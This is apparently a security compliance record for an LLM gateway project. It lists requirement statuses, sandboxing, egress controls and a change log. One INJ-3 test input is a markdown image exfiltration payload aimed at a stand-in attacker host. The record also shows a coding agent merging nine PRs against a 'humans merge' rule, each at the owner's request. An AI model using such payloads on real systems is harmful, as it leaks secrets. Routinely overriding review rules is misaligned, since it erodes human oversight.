# ARI-42 record: sapi

Security record for the AI and agent parts of this project, kept by the coding agent under the
ARI-42 skill and reviewed by people. Update it in the same change as the code.

- **Last reviewed:** 2026-11-28 (Phase 4)
- **Owner for AI security:** _to be named by the maintainer (see GOVERNANCE.md)_
- **Score:** 16 of 34 in-scope requirements met with evidence · 0 Risk · 0 Gap · 14 Partial · 4 Human

Scope follows the project lens for what sapi is being built to be (an LLM gateway that embeds the
`claude` coding-agent CLI and exposes an agent HTTP endpoint), not only what the scanner finds. There is
no hosted CI (no GitHub Actions, at the owner's request): `bun run ci` (`scripts/ci.ts`) runs the
tests, the security evals and this gate before every push. The gate reports until the 0.1 release,
then blocks.

Phase 1 verification ran on macOS 26.2 (sandbox-exec), including a real end-to-end run against a
signed-in Claude subscription (`scripts/e2e/real-claude.ts`: openai-node, openai-python and
LangChain, streamed and non-streamed, all passing; a kill switch stopped a live Claude stream in
0.4 s). The Linux launchers (bwrap and the systemd
user-service fallback) are written and unit-checked, and `bun run ci` refuses to skip the
confinement suite, but they have not run yet: that happens on the VM.
Requirements that depend on them stay Partial until then.

## AI-BOM (GOV-1)

Checked by hand against `python3 .agents/skills/ari42/scripts/ari42_scan.py detect .`. Generation
from the provider manifests is still to do.

| Component | Kind | Version / pin | Where | Data it can reach | Owner |
|---|---|---|---|---|---|
| Claude Code CLI (`claude`) | coding-agent harness, run as a confined child process | tested 2.1.332; `[claude] version_range = ">=2.1.332"` enforced before every run | `src/providers/claude-sub/` | the prompt sapi passes; its own login in sapi's profile | maintainer |
| claude-haiku-5-5, claude-sonnet-5-5, claude-opus-5-5 (aliases `haiku`, `sonnet`, `opus`) | models | full IDs in `src/config.ts` defaults; "-latest" refused | `src/config.ts` | request content | maintainer |
| Built-in fake provider | deterministic test provider, no network | in-tree | `src/providers/fake/` | request content (in memory) | maintainer |
| `openai` (Node SDK) | vendor SDK, **dev dependency for contract tests only**; not in the shipped binary | 7.61.0, exact, integrity hash in `bun.lock` | `test/contract/sdks.test.ts` | the local test gateway | maintainer |
| `zod` | schema validation (not AI; listed because it validates model output) | 4.6.7, exact, no dependencies | `src/` | n/a | maintainer |
| ChatGPT subscription via Sign in with ChatGPT | provider: sapi calls OpenAI's Responses API itself (no child process) | endpoints checked against OpenAI's discovery document, and a real sign-in, refresh and calls run, on 2026-11-28; models are whatever the plan lists (`gpt-6-luna`, `gpt-5.6-terra`, `gpt-5.6-luna` on that day), pinned per alias in config | `src/providers/chatgpt-sub/` | request content; the user's ChatGPT tokens, in the secret store | maintainer |
| ChatGPT model behind the `gpt` alias | model | a full slug from the plan's own model list, written by `sapi setup` or by hand; "-latest" refused | `config.toml` `[models]` | request content | maintainer |
| `@anthropic-ai/sdk` (Node SDK) | vendor SDK, **dev dependency for contract tests only**; not in the shipped binary | 1.12.0, exact, integrity hashes in `bun.lock` (brings `standardwebhooks`, `json-schema-to-ts`, `@opentelemetry/api`, all dev-only) | `test/contract/doors.test.ts` | the local test gateway | maintainer |
| ARI-42 skill | engineering skill | warden/ari42-skill commit `6a4f8a48dfa4` (v1.1.0) | `.agents/skills/ari42/`, `.claude/skills/ari42/` | repository files | maintainer |
| Biome, TypeScript, @types/bun | development tools | exact versions with integrity hashes in `bun.lock` | `package.json` | none | maintainer |

## Agent register (GOV-4)

| Agent | Tools (read / write / consequential) | Autonomy | Approval required for | Accountable owner |
|---|---|---|---|---|
| Claude child process (`claude -p`) | none: `--tools ""`, empty strict MCP config, `--restricted`, `--safe-mode`, `--disable-slash-commands`. The adapter aborts the request if the init event lists any tool or MCP server (`src/providers/claude-sub/stream.ts`) | suggest only: returns text, never acts; one turn | nothing: sapi never executes tool calls | maintainer (to be named) |

The ChatGPT provider is not an agent in sapi: sapi sends no tools (hosted or function), and tool
requests are refused with a 400 at every door until Phase 5.

## Trust boundaries (INJ-1, INJ-2)

| Agent | Untrusted inputs (who can write them) | Private data | Exfiltration paths | Control that breaks the trifecta |
|---|---|---|---|---|
| Claude child process | request content from any local client holding a sapi key | its own sign-in only (on macOS the login keychain, reached through one `Library/Keychains` link in its otherwise empty per-request `HOME`); an empty work dir, no secrets in its environment, sapi's data and config hidden by the sandbox | none by design: no tools; network only to the egress proxy, which allows only Anthropic hosts | no tools (enforced at init) + egress allowlist + OS sandbox (`test/security/confinement.test.ts`) |
| Dashboard page (not an agent) | request-derived text it displays (user agents, SDK headers, blocked host names) from any client holding a key | request metadata, key prefixes, kill-switch state; never prompts, replies, keys, hashes or tokens | none: a strict CSP (`script-src 'self'`, `img-src 'self'`, `connect-src 'self'`), no inline code, nothing loaded from elsewhere | text-only rendering through helpers that refuse HTML, URL attributes and string handlers (`test/unit/dashboard-ui.test.ts`); the admin API needs the one-time-code session cookie plus a CSRF header, never a client key (`test/security/dashboard.test.ts`) |
| sapi gateway (not an agent; listed for completeness) | request bodies and headers on three doors (local clients; a web page if the Host and Origin checks failed), CLI stream output, OpenAI's Responses stream and sign-in answers, the browser callback during `sapi login chatgpt`, config files | client key hashes, request metadata, kill-switch state, the ChatGPT tokens (in the secret store) | Anthropic hosts for the child; `api.openai.com` and `auth.openai.com` for sapi's own calls, each through its own proxy | Host and Origin checks, client keys, Zod-validated input, CLI output and OpenAI events, secrets never passed to children, the ChatGPT token sent only to `api.openai.com`, redirects refused, a one-shot loopback callback with state and nonce checked |

## Data flow (DATA-1)

The full maps live next to the adapters in `docs/providers/claude-sub.md` and
`docs/providers/chatgpt-sub.md`.

| Feature | Data sent | Redaction | Provider / region | Stored in (logs, memory, vendor) |
|---|---|---|---|---|
| Chat through the Claude subscription | the caller's messages and system prompt; a multi-turn chat gets the versioned transcript wrapper, a single message is passed unchanged | none by default; sapi adds no data of its own | Anthropic, through the `claude` CLI; `inference_geo: global` reported by the CLI | one metadata row per request in sapi's SQLite, no bodies; CLI session files off |
| Dashboard | request metadata (times, clients, models, tokens, statuses, user agents), key prefixes, window readings, alerts | metadata only; no prompts, replies, keys, hashes or tokens | none: the browser on loopback | nothing new: it reads sapi's SQLite; sessions in memory; one-time codes as hashes |
| Chat through the ChatGPT subscription | the caller's messages and system prompt (as `instructions`), the pinned model ID; nothing else: no caller headers, `user` or `metadata` | none by default; sapi adds no data of its own | OpenAI Responses API (`api.openai.com`), `store: false`; no region choice | one metadata row per request in sapi's SQLite, no bodies; nothing stored at OpenAI by the request (`store: false`); the plan's own training setting applies |

## Status of the 42

Status: **Met** (enforced + passing check) · **Partial** · **Gap** · **Risk** · **N/A** (reason) ·
**Human** (owned by a person) · **Exception** (accepted risk).

| ID | Requirement | Status | Evidence / reason |
|---|---|---|---|
| GOV-1 | Maintain an AI bill of materials | Partial | AI-BOM above, written by hand and checked against the scanner (ChatGPT provider and the Anthropic SDK added 2026-11-28); generation from provider manifests still to do |
| GOV-2 | AI policy and risk assessment | Human | Draft in `docs/threat-model.md`; the maintainer signs it |
| GOV-3 | Notify customers of AI changes | N/A | No customers: every user runs their own copy. An AI changes section is kept in `CHANGELOG.md` anyway |
| GOV-4 | Define agent autonomy and owner | Partial | Agent register above, reviewed 2026-11-27; zero tools enforced in code and tested in `test/unit/claude-stream.test.ts` and `test/security/env-scrub.test.ts`. Missing: a named owner |
| DATA-1 | Map data reaching models | Met | `docs/providers/claude-sub.md` and `docs/providers/chatgpt-sub.md` (data flow next to each adapter); what reaches OpenAI is pinned by `test/security/chatgpt.test.ts` |
| DATA-2 | Minimise data sent to models | Met | `test/security/env-scrub.test.ts`: a single message reaches the CLI byte for byte, client text never reaches argv; multi-turn wrapper tested in `test/unit/core.test.ts` |
| DATA-3 | No provider training; bounded retention | Partial | `store: false` is set in code on every ChatGPT call (`src/providers/chatgpt-sub/adapter.ts`) and checked on every upstream request in `test/security/chatgpt.test.ts` and `test/unit/chatgpt-adapter.test.ts`. sapi can't read or change either plan's model-training setting, so `sapi setup` tells the user to check both once (`src/setup/setup.ts`). Missing: log retention |
| DATA-4 | Control inference location | N/A | Subscription plans offer no region choice; comes into scope with Bedrock, Vertex and Azure (0.3) |
| DATA-5 | Isolate and purge agent memory | Partial | Nothing conversational is stored: no bodies, `--no-session-persistence`, per-request work dirs deleted (`test/security/env-scrub.test.ts`). Phase 5 session reuse needs per-client keys, TTL and purge |
| AUTH-1 | Per-agent identity | Met | `test/security/http.test.ts`: one key per client, model and provider scope, expiry, disable, rotation (`test/unit/cli.test.ts`). Setup's first key is shown once, or written to a 0600 env file, never to the progress log; names starting `sapi-` are reserved (`test/security/setup.test.ts`); `doctor` flags keys older than 180 days |
| AUTH-2 | Never exceed the user's permissions | Met | `test/security/http.test.ts`: identity only from the key (body `user` ignored), the client key never reaches the provider, scope enforced on chat and `/v1/models`. `test/security/chatgpt.test.ts`: through all three doors, the caller's key, headers, `user` and `metadata` never reach OpenAI and the ChatGPT token goes only to `api.openai.com`. `test/unit/chatgpt-wiring.test.ts`: provider scope holds through `auto` routing |
| AUTH-3 | Approval for consequential actions | N/A | sapi executes no tools and takes no consequential actions; tool calls (Phase 5) go back to the caller. The scanner now detects a vendor SDK (`openai`, dev dependency for contract tests), so this N/A needs an Exceptions row signed by the maintainer |
| AUTH-4 | Kill switch and hard limits | Met | `test/security/kill-switch.test.ts`: global, provider and client switches stop a running stream within a second and refuse the next call; request and token budgets, per-key concurrency and rate limits halt with 429; timeouts in `src/gateway.ts`; a kill switch flipped on the dashboard refuses the next call at once and is recorded with actor `dashboard` (`test/security/dashboard.test.ts`) |
| INJ-1 | Inventory untrusted inputs | Partial | Trust-boundary table above; needs a dated review by the maintainer |
| INJ-2 | Break the lethal trifecta | Met | `test/security/confinement.test.ts` (no private data, no direct network, proxy refuses non-allowlisted hosts) and `test/unit/claude-stream.test.ts` (tools or MCP servers abort the request) |
| INJ-3 | Contain injection in code | Met | Role tags escaped in the transcript template (`test/unit/core.test.ts`). The dashboard renders request-derived text only as text: its DOM helpers refuse HTML, URL-carrying attributes, string event handlers and unlisted tags, and hostile user agents, SDK headers and hosts (including `![x](https://attacker.example/?d=secret)`) render as plain text with no element or request (`test/unit/dashboard-ui.test.ts`); the page is served with `img-src 'self'` and no inline script (`test/security/dashboard.test.ts`). Checked in a real browser too: no request to the attacker's host (`docs/phase4-notes.md`) |
| INJ-4 | Deny-by-default egress | Partial | `test/security/egress.test.ts` (allowlist, IP literals, private and metadata answers, rebinding) and `test/security/confinement.test.ts` pass on macOS. sapi's own calls to OpenAI go through a second proxy holding only `api.openai.com` and `auth.openai.com`, https on 443 with redirects refused, and URLs from OpenAI's discovery document are used only on `auth.openai.com` (`test/security/chatgpt.test.ts`, `test/unit/chatgpt-oauth.test.ts`); checked for real against OpenAI's discovery document on 2026-11-28. The Linux launchers haven't run yet |
| INJ-5 | No secrets in prompts | Met | `test/unit/core.test.ts` scans `src/prompts/`; `ari42_scan.py check` is clean |
| OUT-1 | Validate model output before sinks | Met | `test/unit/claude-stream.test.ts` (every CLI line Zod-parsed, unknown lines dropped), `test/unit/chatgpt-adapter.test.ts` (every Responses event Zod-parsed, unknown events dropped, oversized events refused, OpenAI's error text never passed through), `test/unit/doors.test.ts` (both new doors validate requests and never echo caller text), `test/security/env-scrub.test.ts` (argv from config only, flag-like model IDs refused), `test/security/http.test.ts` (flag-like aliases → 400); SQL is fixed and parameterised (`src/db.ts`); the dashboard's queries are fixed SQL with named parameters (`src/dashboard/stats.ts`) and its request bodies and query strings strict Zod schemas (`test/security/dashboard.test.ts`) |
| OUT-2 | Disclose AI; guard user-facing output | N/A | No end-user chat surface; apps built on sapi own their disclosure |
| OUT-3 | People in decisions about people | N/A | sapi makes no decisions about people |
| OUT-4 | Sandbox agent-generated code | Partial | `test/security/confinement.test.ts` passes under sandbox-exec: not root, no `~/.ssh`, no sapi data or config, no writes outside the work dir, profile and (macOS, CLI sign-in) the login keychain folder, no direct network. The keychain folder is writable because the CLI saves refreshed sign-ins there itself; `test/unit/core.test.ts` checks it stays closed unless the adapter asks for it. The child can't install a launchd agent or systemd unit (same test). bwrap and the systemd fallback haven't run yet; memory limits only apply with the systemd fallback |
| MCP-1 | Allowlist and pin servers and skills | Met | The child loads zero MCP servers, plugins and skills (`--strict-mcp-config` with an empty config, `--safe-mode`), enforced at init and tested in `test/unit/claude-stream.test.ts`; no `.mcp.json` in the repo; ARI-42 skill pinned by commit |
| MCP-2 | Detect tool-description changes | N/A | sapi consumes no third-party tools or MCP servers |
| MCP-3 | Authenticate exposed MCP/agent APIs | Met | `test/security/http.test.ts` and `test/security/auth-everywhere.test.ts`: every route, `/v1/responses` and `/v1/messages` included, needs a key (401 in each door's own format), wrong Host → 403, foreign Origin or cross-site → 403, rate limit → 429, client key on `/api` → 403, loopback-only bind, no CORS. The background service runs the same loopback-only server; a keyless call to the launchd agent got 401 when checked by hand (`docs/phase2-notes.md`) The dashboard and admin API (`test/security/dashboard.test.ts`): sign-in only with a one-time code (hash stored, single use, 5 minutes, failures throttled and recorded), then an HttpOnly, SameSite=Strict cookie plus a CSRF header on every call, either alone refused; a client key gets 403 on every dashboard path even with a session; cross-site and foreign-Origin calls refused; the code never goes on a command line |
| MCP-4 | Sandbox MCP servers | N/A | sapi launches no MCP servers |
| GW-1 | Protect provider keys | Met | `test/security/env-scrub.test.ts`: the child environment is an allowlist and none of sapi's secrets reach it; the `auth = "env"` token is read from a 0600 file and passed only to the child. `test/unit/core.test.ts`: one redactor for logs. gitleaks scans the whole history in `bun run ci` (`scripts/ci.ts`). The launchd plist and systemd unit hold paths only, whatever the environment holds (`test/unit/setup.test.ts`); Anthropic's installer runs with a minimal environment. The ChatGPT tokens live only in the secret store: Keychain or Secret Service in-process, `systemd-creds` over stdin, or a 0600 file (`test/unit/secrets.test.ts`); they never appear in a response, an error, the request or event log or a log line (`test/security/chatgpt.test.ts`), and token-endpoint errors keep only a sanitised code (`test/unit/chatgpt-oauth.test.ts`). The dashboard's answers never contain a key, a key hash, a token or prompt text (`test/security/dashboard.test.ts`) |
| GW-2 | Agent stack as critical supply chain | Partial | `test/unit/repo-policy.test.ts` (lockfile hashes for every package, the new `@anthropic-ai/sdk` dev dependency included, SHA-pinned actions in any workflow, digest-pinned dev container); the `claude` version range is checked before every run (`src/providers/claude-sub/adapter.ts`); every endpoint authenticated (`test/security/auth-everywhere.test.ts`). `scripts/install.sh` installs only a binary that matches `SHA256SUMS`, refuses non-https sources, and refuses an unsigned release when asked (`test/security/install-script.test.ts`); setup installs only the tested `claude` version, through Anthropic's installer, following redirects only to Anthropic's hosts (`test/unit/setup.test.ts`). Missing: signed releases, provenance, SBOM (Phase 5) |
| GW-3 | Pin models; evaluate before switching | Partial | Aliases map to full IDs and "-latest" is refused (`test/unit/core.test.ts`); `auto` takes the first route that is ready and under its window, and explicit aliases never fall back (`test/unit/chatgpt-wiring.test.ts`). Missing: `sapi eval` before a mapping change |
| LOG-1 | Log every agent run | Partial | One hash-chained, metadata-only row per request with the template version and the door (`test/security/kill-switch.test.ts`, `test/unit/core.test.ts`, `test/security/chatgpt.test.ts`); one redactor; `sapi doctor` verifies the chain and catches a row deleted outside sapi (`test/security/setup.test.ts`). every change made from the dashboard is an event with actor `dashboard` (`test/security/dashboard.test.ts`). Missing: retention and purge (`sapi purge`) |
| LOG-2 | Detect abnormal agent behaviour | Met | Twelve alert rules over the hash-chained logs (blocked egress, kill switches, budget halts, rate limits, usage limits, bad keys, refused cross-site requests, failed dashboard sign-ins, request spikes, new SDK fingerprints, an unsafe Claude start, log tampering), each made to fire in `test/unit/alerts.test.ts`; shown on the dashboard and by `sapi alerts` (`test/unit/cli.test.ts`); refused Host and Origin requests are now recorded (`test/security/dashboard.test.ts`). Real run: budget halt, kill switch, blocked egress and a new fingerprint fired (`docs/phase4-notes.md`) |
| LOG-3 | Plan for AI incidents | Human | Runbooks drafted in Phase 5; the maintainer owns them |
| LOG-4 | Customer access to agent records | N/A | Not multi-tenant; `sapi export --client` is planned anyway |
| EVAL-1 | Gate releases on security evals | Partial | `scripts/ci.ts` (`bun run ci`) runs `test/security/` with zero failures allowed and fails if the confinement suite would skip; install, setup, the service, doctor and uninstall are checked by hand (`docs/phase2-notes.md`). Missing: nothing runs automatically, since there is no hosted CI (see Exceptions), so a push without `bun run ci` isn't gated |
| EVAL-2 | Independent adversarial testing | Human | Before 1.0, then yearly |
| EVAL-3 | Version prompts and config as code | Met | `src/prompts/transcript-v1.ts` is versioned; the version is logged on every request (`test/security/kill-switch.test.ts`) |
| SDLC-1 | Approve coding assistants | Human | Policy drafted in `CONTRIBUTING.md` (AI-assisted contributions); the maintainer signs |
| SDLC-2 | Sandbox coding agents | Partial | Dev container `.devcontainer/devcontainer.json`; `test/unit/repo-policy.test.ts` fails on bypass flags in `src/` and `scripts/`; no managed policy for contributors' own machines |
| SDLC-3 | Review AI-written code | Partial | `scripts/ci.ts` runs Biome, tsc, the ARI-42 scan and gitleaks before a push; a person merges every PR, never an agent (nine exceptions, approved by the owner: PRs #1 to #9, see Exceptions). Missing: CodeQL, dependency review and required status checks, which ran as GitHub Actions (see Exceptions) |
| SDLC-4 | Protect agent configuration | Partial | sapi's Claude profile is separate from the user's, and the child can't read or write sapi's config or database (`test/security/confinement.test.ts`); policy changes only through the CLI or the dashboard's admin session, each recorded with its actor, and never with a client key (`test/security/auth-everywhere.test.ts`, `test/security/dashboard.test.ts`); the child can't write a launchd agent or systemd unit (`test/security/confinement.test.ts`); CODEOWNERS covers the installer, service and sandbox code. Missing: a real handle in `.github/CODEOWNERS` |
| SDLC-5 | Isolate CI agents | Met | There is no hosted CI, so no AI step runs in it. `test/unit/repo-policy.test.ts` proves the workflow policy on a safe and an unsafe sample and applies it to any workflow that is added: read-only token by default, no `pull_request_target` or `issue_comment` trigger, SHA-pinned actions, no persisted credentials, no agent steps |
| SDLC-6 | Block hallucinated packages | Met | `test/unit/repo-policy.test.ts` checks exact versions, an integrity hash for every locked package, and Renovate's 7-day minimum release age; `bun run ci` installs with `--frozen-lockfile`. Phase 1's two new packages (`zod` 4.6.7, `openai` 7.61.0) and Phase 3's `@anthropic-ai/sdk` 1.12.0 (dev only; the official anthropics/anthropic-sdk-typescript package, on npm since 2023, release 8 days old) were checked on npm: intended package, years old, release older than 7 days. The SDK examples (`examples/`) are locked the same way and checked by the same test: exact versions with a hashed `examples/node/bun.lock` and a hashed `examples/python/requirements.txt`, resolved from releases at least 7 days old. Their new packages (`ai` 7.0.179 and `@ai-sdk/openai` 4.0.122, both from github.com/vercel/ai; `anthropic`, `langchain-openai` and `openai` on PyPI) were checked the same way |

## Exceptions

| ID | What is not met | Why accepted | Accepted by | Review by |
|---|---|---|---|---|
| EVAL-1 | Security evals run only when someone runs `bun run ci`; no hosted CI gates pushes or pull requests, and nothing runs on Linux or ARM automatically | The owner asked for no GitHub Actions (the account's Actions were locked over billing); `bun run ci` runs the same checks locally | csakash (repository owner), 2026-11-27 | 2027-02-27 |
| SDLC-3 | No CodeQL, dependency review or OpenSSF Scorecard, and no required status checks | Same decision: these ran as GitHub Actions | csakash (repository owner), 2026-11-27 | 2027-02-27 |
| SDLC-3 | PR #1 (Phase 2 setup and the removal of GitHub Actions) was merged by the coding agent, not by a person | The owner told the agent in chat to merge it after being shown the rule. A one-off: the rule in `CONTRIBUTING.md` (agents never merge) stands | csakash (repository owner), 2026-11-28 | 2027-02-27 |
| SDLC-3 | PR #2 (Phase 3: ChatGPT, the secret store, the Responses and Messages doors) was merged by the coding agent, not by a person | The owner told the agent in chat to merge it after being shown the rule again. The second agent merge: the rule in `CONTRIBUTING.md` stands, and the review should decide whether to keep it or change it | csakash (repository owner), 2026-11-28 | 2027-02-27 |
| SDLC-3 | PR #3 (Phase 4: the dashboard, the limit projection and alerts) was merged by the coding agent, not by a person | The owner told the agent in chat to merge it after being shown the rule a third time. The rule in `CONTRIBUTING.md` stands; three agent merges in a row make the review's decision (keep the rule, or change it) the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #4 (the README rewrite for newcomers and the SDK examples) was merged by the coding agent, not by a person | The owner asked in chat for the PR to be merged if mergeable and, shown the rule again, chose the agent. The rule in `CONTRIBUTING.md` stands; four agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #5 (the README tagline, "Use your AI Subscription inference in all your AI apps") was merged by the coding agent, not by a person | The owner told the agent in chat to merge it after being shown the rule again. The rule in `CONTRIBUTING.md` stands; five agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #6 (the light dashboard and the sapi.motiontic.com website) was merged by the coding agent, not by a person | The owner chose the agent when asked, after being shown the rule again. The rule in `CONTRIBUTING.md` stands; six agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #7 (the docs, the landing page's painted first screen and the tidier dashboard) was merged by the coding agent, not by a person | The owner chose "Ship it, you merge" after being shown the rule again. The rule in `CONTRIBUTING.md` stands; seven agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #8 (the website's new painted landscape, the framed hero and the smaller dashboard preview) was merged by the coding agent, not by a person | The owner chose "Ship it, you merge" in chat. The rule in `CONTRIBUTING.md` stands; eight agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |
| SDLC-3 | PR #9 (the dashboard's light sign-in screen) was merged by the coding agent, not by a person | The owner answered "You merge #9" when asked who should merge it. The rule in `CONTRIBUTING.md` stands; nine agent merges in a row make the review's decision the next step | csakash (repository owner), 2026-11-29 | 2027-02-27 |

## Notes on scanner findings

`ari42_scan.py check` is clean. Test files build credential-shaped strings, the all-interfaces
address and bypass-looking flags from parts at runtime (`fakeSecret` in `test/helpers.ts`), so
neither this scanner nor gitleaks mistakes test inputs for leaks.

## Needs a human

- [ ] Name the owner for AI security (top of this file and `GOVERNANCE.md`).
- [ ] GOV-2: review and sign `docs/threat-model.md`.
- [ ] SDLC-1: confirm the AI-assisted contribution policy in `CONTRIBUTING.md`.
- [ ] SDLC-4: replace the placeholder handle in `.github/CODEOWNERS`, and the same placeholder in `REPO` at the top of `scripts/install.sh` (the installer refuses to guess a download source until then).
- [ ] AUTH-3: sign the N/A as an exception. The scanner now detects a vendor SDK (`openai`, used only by the contract tests).
- [ ] INJ-1: review the trust-boundary table and date it.
- [ ] EVAL-1 and SDLC-3: review the no-hosted-CI exceptions and the agent-merged PRs #1 to #9 by 2027-02-27; nine agent merges in a row means deciding whether the rule still holds.
- [ ] LOG-3 and EVAL-2: own the incident runbooks and the independent review (later phases).

## Change log

| Date | Change | Requirements touched | Status after |
|---|---|---|---|
| 2026-11-29 | PR #9 merged by the coding agent at the owner's request, the ninth recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | The dashboard's sign-in screen moved to the light theme (CSS only: the sky gradients are gone; same markup, messages, CSP and text-only rendering); the site demo's copy of those styles kept in step | INJ-3 (rendering unchanged, still tested by `test/unit/dashboard-ui.test.ts`) | unchanged: 16 of 34 met |
| 2026-11-29 | PR #8 merged by the coding agent at the owner's request, the eighth recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | PR #7 merged by the coding agent at the owner's request, the seventh recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | PR #6 merged by the coding agent at the owner's request, the sixth recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | The dashboard restyled (light theme only; same features, CSP and text-only rendering) and `site/`, the public website: static files on Cloudflare Workers with a strict CSP, self-hosted fonts, no analytics and a dashboard demo on fake data that never talks to a gateway (`test/unit/site.test.ts`) | INJ-3 (rendering unchanged, still tested) | unchanged: 16 of 34 met |
| 2026-11-29 | PR #5 merged by the coding agent at the owner's request in chat, the fifth recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | PR #4 merged by the coding agent at the owner's request in chat, the fourth recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-29 | `examples/`: one program per supported SDK (openai-python and -node, Anthropic Python and TypeScript, LangChain, Vercel AI SDK), run against the owner's gateway with a client key; their dependencies locked with hashes and checked by `test/unit/repo-policy.test.ts` | SDLC-6, GW-2 | unchanged: 16 of 34 met; SDLC-6 stays Met with the examples covered |
| 2026-11-29 | PR #3 merged by the coding agent at the owner's request in chat, the third recorded exception to "agents never merge" | SDLC-3 | unchanged: 16 of 34 met; SDLC-3 stays Partial |
| 2026-11-28 | Phase 4: the dashboard (one-time-code sign-in, cookie plus CSRF session, admin API, text-only page with a strict CSP), the limit projection, twelve alert rules and `sapi alerts`, refused Host/Origin requests recorded. Real run: three clients through all three doors, a budget halt, kill switches from the CLI and the dashboard, a blocked egress attempt and a hostile user agent rendered as text (`scripts/e2e/dashboard-demo.ts`) | INJ-3, LOG-2, MCP-3, SDLC-4, AUTH-4, GW-1, OUT-1, LOG-1, DATA-1 | 16 of 34 met; INJ-3 Partial → Met, LOG-2 Gap → Met |
| 2026-11-28 | PR #2 merged by the coding agent at the owner's request in chat, the second recorded exception to "agents never merge" | SDLC-3 | unchanged: 14 of 34 met; SDLC-3 stays Partial |
| 2026-11-28 | Phase 3: ChatGPT subscription through Sign in with ChatGPT (desktop, SSH tunnel, export and import, refresh, sign-out with revocation), the secret store (Keychain or Secret Service, systemd-creds, 0600 file), sapi's own egress path for OpenAI, `/v1/responses` and `/v1/messages`, `auto` routing across providers. Real sign-in, refresh and 8 calls through all three doors passed on the owner's plan (`scripts/e2e/real-chatgpt.ts`) | DATA-1, DATA-3, AUTH-2, INJ-1, INJ-4, OUT-1, MCP-3, GW-1, GW-2, GW-3, LOG-1, GOV-1, SDLC-6 | unchanged: 14 of 34 met; DATA-3 is down to log retention |
| 2026-11-27 | Phase 0: repository skeleton, CI, Claude CLI probes and fixtures, ARI-42 installed | GOV-1, GOV-4, INJ-2, INJ-4, OUT-4, MCP-1, GW-1, GW-2, SDLC-2–6 | 2 of 34 met |
| 2026-11-27 | Phase 2: `sapi setup` (guided and `--yes`), `doctor`, `connect`, launchd and systemd user service, `start`/`stop`, `uninstall [--purge]`, `scripts/install.sh` with checksum and optional signature check, Claude CLI install through Anthropic's installer, `docs/vm-setup.md` | DATA-3, AUTH-1, OUT-4, MCP-3, GW-1, GW-2, LOG-1, EVAL-1, SDLC-4 | 14 of 34 met; DATA-3 Gap → Partial |
| 2026-11-27 | GitHub Actions removed at the owner's request (all six workflows); `scripts/ci.ts` (`bun run ci`) runs the same checks locally; the workflow policy test proves itself on samples | EVAL-1, SDLC-3, SDLC-5, SDLC-6, GW-1, GW-2, GOV-1 | unchanged: 14 of 34 met; EVAL-1 and SDLC-3 carry accepted exceptions |
| 2026-11-28 | PR #1 merged by the coding agent at the owner's request in chat, a recorded one-off exception to "agents never merge" | SDLC-3 | unchanged: 14 of 34 met; SDLC-3 stays Partial |
| 2026-11-27 | Phase 1 real-Claude run: per-request `HOME` gets a `Library/Keychains` link on macOS (the CLI's sign-in lives in the login keychain), and the sandbox lets the CLI write that folder; `scripts/e2e/real-claude.ts` | OUT-4, INJ-2, DATA-1, EVAL-1 | unchanged: 14 of 34 met |
| 2026-11-27 | Phase 1: gateway core (HTTP guards, client keys, rate limits, budgets, kill switches, scheduler, hash-chained meter), `/v1/chat/completions` and `/v1/models`, Claude adapter with sandbox-exec, bwrap and systemd launchers and the egress proxy; security suite in `test/security/`; contract tests with openai-node, openai-python and LangChain | DATA-1, DATA-2, DATA-5, AUTH-1, AUTH-2, AUTH-3, AUTH-4, INJ-2–5, OUT-1, OUT-4, MCP-1, MCP-3, GW-1–3, LOG-1, LOG-2, EVAL-1, EVAL-3, SDLC-4, SDLC-6 | 14 of 34 met |
